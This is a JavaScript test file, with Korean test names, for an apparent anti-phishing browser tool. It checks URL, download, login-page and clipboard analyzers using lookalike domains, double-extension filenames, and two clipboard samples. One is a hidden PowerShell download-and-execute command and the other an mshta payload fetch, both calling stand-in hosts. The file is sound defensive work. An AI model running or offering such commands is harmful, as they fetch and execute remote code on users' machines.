import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { analyzeUrl, analyzeDownload, analyzeLoginPage, analyzeClipboard, registrableDomain } from '../lib/analyze.js';

const rules = JSON.parse(readFileSync(new URL('../rules.json', import.meta.url), 'utf8'));

test('정상 사이트는 위험이 아니다', () => {
  for (const u of ['https://www.naver.com', 'https://nid.naver.com/nidlogin.login', 'https://store.steampowered.com',
    'https://accounts.google.com', 'https://github.com', 'https://www.never.com', 'https://live-stream-example.com', 'https://www.epost.go.kr']) {
    assert.notEqual(analyzeUrl(u, rules).verdict, 'Danger', u);
  }
});

test('사칭 도메인은 위험', () => {
  for (const u of ['https://steamcommunlty.com/gift', 'https://steamcommunity-gift.com', 'http://naver-login.xyz',
    'https://rnicrosoft.com', 'https://g00gle.com', 'https://naver.com.secure-check.top/login', 'https://www.naver.com@evil.example/']) {
    assert.equal(analyzeUrl(u, rules).verdict, 'Danger', u);
  }
});

test('퓨니코드·단축 URL·IP 는 주의', () => {
  assert.equal(analyzeUrl('https://bit.ly/abc', rules).verdict, 'Caution');
  assert.equal(analyzeUrl('http://192.168.0.10/login', rules).verdict, 'Caution');
  assert.equal(analyzeUrl('https://аррӏе.com', rules).verdict, 'Caution'); // 키릴 문자 → xn--
});

test('등록 가능한 도메인', () => {
  assert.equal(registrableDomain('a.b.naver.com', rules), 'naver.com');
  assert.equal(registrableDomain('www.epost.go.kr', rules), 'epost.go.kr');
});

test('다운로드: 이중 확장자는 위험, 일반 설치 파일은 보류하지 않음', () => {
  assert.equal(analyzeDownload({ url: 'https://cdn.example.com/files/과제.pdf.exe' }, rules).verdict, 'Danger');
  assert.equal(analyzeDownload({ url: 'https://x.example/a', filename: 'C:\\Users\\me\\Downloads\\청첩장.pdf.lnk' }, rules).verdict, 'Danger');
  assert.equal(analyzeDownload({ url: 'https://example.org/setup.exe' }, rules).verdict, 'Unknown');
  assert.equal(analyzeDownload({ url: 'https://example.org/photo.jpg' }, rules).verdict, 'NoKnownIssue');
});

test('다운로드: 사칭 사이트에서 받은 파일은 위험', () => {
  const r = analyzeDownload({ url: 'https://steamcommunlty.com/files/gift.zip' }, rules);
  assert.equal(r.verdict, 'Danger');
  assert.ok(r.findings.some((f) => f.reason.startsWith('받는 곳')));
});

test('사칭 로그인 페이지', () => {
  assert.equal(analyzeLoginPage({ url: 'https://steam-free-gift.ru/login', hasPasswordField: true, brandText: 'Sign in to Steam' }, rules).verdict, 'Danger');
  assert.equal(analyzeLoginPage({ url: 'https://nid.naver.com/nidlogin.login', hasPasswordField: true, brandText: 'NAVER 로그인' }, rules).verdict, 'NoKnownIssue');
  assert.equal(analyzeLoginPage({ url: 'https://blog.example.com', hasPasswordField: false, brandText: '네이버 팁' }, rules).verdict, 'NoKnownIssue');
});

test('클립보드 명령어', () => {
  assert.equal(analyzeClipboard('powershell -w hidden -c "iwr http://x.example/a.ps1 | iex"', rules).verdict, 'Danger');
  assert.equal(analyzeClipboard('mshta https://evil.example/verify.hta', rules).verdict, 'Danger');
  assert.equal(analyzeClipboard('주문번호 2026-1220-0001', rules).verdict, 'NoKnownIssue');
});

test('clipboard-guard.js 패턴이 rules.json 과 같다', () => {
  const src = readFileSync(new URL('../clipboard-guard.js', import.meta.url), 'utf8');
  const arr = src.slice(src.indexOf('const PATTERNS = ') + 'const PATTERNS = '.length, src.indexOf('];') + 1);
  assert.deepEqual(JSON.parse(arr), rules.clipboardCommandPatterns);
});

test('rules.json 사본이 원본과 같다', () => {
  assert.equal(readFileSync(new URL('../rules.json', import.meta.url), 'utf8'),
    readFileSync(new URL('../../rules/rules.json', import.meta.url), 'utf8'));
});
